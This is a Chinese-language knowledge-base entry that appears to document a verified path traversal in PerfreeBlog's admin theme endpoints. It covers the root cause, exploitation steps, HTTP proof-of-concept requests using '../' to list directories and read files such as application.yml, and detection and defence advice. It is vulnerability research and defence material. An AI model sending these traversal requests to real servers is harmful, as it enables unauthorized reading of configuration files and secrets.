---
id: web-generic-file-inclusion-perfreeblog-theme-path-traversal-read
title: PerfreeBlog 后台主题文件接口 path 未规范化：getFileListByTheme 目录遍历泄露绝对路径 + getFileContent 任意文件读取
type: scenario
domain: web
path: web/generic/file-inclusion
technique: theme-path-param-traversal-list-and-read
tags:
- web
- java
- spring-boot
- path-traversal
- arbitrary-file-read
- directory-listing
- authenticated
- blog
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1063
  verified_at: '2026-12-11T04:36:10+08:00'
  notes: 已对照原文与图07-10核对：getFileListByTheme path=../ 返回729412字节目录树并泄露Tomcat绝对路径，getFileContent path=../../banner.txt 回显banner；两接口均无../过滤，需后台会话（原文前置链为主页XSS窃取JSESSIONID）；已修正目录树大小为约712KB。
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-perfreeblog-theme-path-traversal-read/
draft: false
kb_aliases:
- PerfreeBlog 任意文件读取
- 主题文件目录遍历
- getFileContent path 穿越
- getFileListByTheme 穿越列目录
---

## 一句话结论

PerfreeBlog 后台主题编辑功能的 `/admin/theme/getFileListByTheme` 与 `/admin/theme/getFileContent` 都把客户端 `path` 参数原样交给 `getThemeDir(path)` 解析文件，没有 `../` 过滤或目录规范化：`path=../` 可递归列出主题目录之外的整个磁盘目录树并回显绝对路径（泄露部署路径与源码结构），`path=../../banner.txt` 可直接读取服务器任意文件内容。

## 原理

- `getFileListByTheme(@RequestParam("path") String path)` → `getThemeDir(path)` 得到 File 后递归 `listFiles()`，把每个文件的 `getAbsolutePath()` 与相对 path 放进 TreeNode 返回；`path=../` 即从主题目录向上穿越，响应中可见 `C:\Java\apache-tomcat-...\webapps\...` 等绝对路径。
- `getFileContent(@RequestParam("path") String path)` → `getThemeDir(path)`；`file.exists()` 为真则 `new FileReader(file).readString()` 直接回显文件内容，`path=../../banner.txt` 读到 Tomcat 工作目录下的任意文本文件。
- 根因：`path` 直接参与 `new File(themeRoot, path)` 式的路径拼接，没有规范化后校验结果仍在主题根内（`getCanonicalPath().startsWith(themeRoot)`），也没有拒绝 `..` 段。
- 接口需要后台会话（管理员），属于后台任意文件读取；文章演示的攻击链是先用用户资料处存储型 XSS 获取管理员 JSESSIONID，再立即用该会话调用本接口读取服务器文件。

## 触发条件

- 目标为 PerfreeBlog，`/admin/theme/getFileListByTheme` 与 `/admin/theme/getFileContent` 可达。
- 攻击者持有有效后台会话（管理员账号，或通过 XSS/会话窃取获得）。
- 主题目录与目标文件存在路径可达关系（`../` 层数按部署位置调整）。

## 利用步骤

1. 获得管理员会话后，请求 `POST /admin/theme/getFileListByTheme`，body `path=../`，获取主题目录外的目录树与绝对路径。
2. 从响应绝对路径推断应用根、配置文件、日志等位置。
3. 请求 `POST /admin/theme/getFileContent`，body `path=../../banner.txt`（或 `../../WEB-INF/classes/application.yml` 等），回显目标文件内容。
4. 调整 `../` 层数与绝对路径读取任意可读文件。

## PoC

```http
POST /admin/theme/getFileListByTheme HTTP/1.1
Host: 127.0.0.1:8080
Cookie: JSESSIONID=<管理员会话>
Content-Type: application/x-www-form-urlencoded; charset=UTF-8

path=../
```

```http
POST /admin/theme/getFileContent HTTP/1.1
Host: 127.0.0.1:8080
Cookie: JSESSIONID=<管理员会话>
Content-Type: application/x-www-form-urlencoded; charset=UTF-8

path=..%2F..%2Fbanner.txt
```

```text
# getFileListByTheme 响应包含主题目录外文件的 filePath 绝对路径（约712KB、729412字节级目录树）
# getFileContent 响应 data 为 banner.txt 内容（ASCII art）
```

## 变体与关联

- 变体：`path` 用绝对路径（Windows 盘符 / Linux `/`）在 `new File(parent, child)` 中可覆盖父路径；配合列目录接口定位高价值文件（配置、密钥、日志）。
- 关联：Halo 后台主题编辑 getTpl 路径穿越任意文件读取（同类主题编辑器读文件）；MuYuCMS editor get_file 任意文件读取（同类后台文件读取回显）。
- 前置链：PerfreeBlog /admin/user/update 的 avatar 存储型 XSS 可在管理员上下文执行脚本并外带 JSESSIONID。

## 检测与防御

- 检测：主题接口请求 path 含 `../`、`..%2F`、绝对路径；响应包含主题目录外路径或敏感文件内容。
- 防御：对 path 做规范化（getCanonicalPath）并校验目标仍在主题根目录内；拒绝 `..`、绝对路径与盘符；主题编辑接口限定管理员角色并加 CSRF/审计；任何读取失败不回显绝对路径。
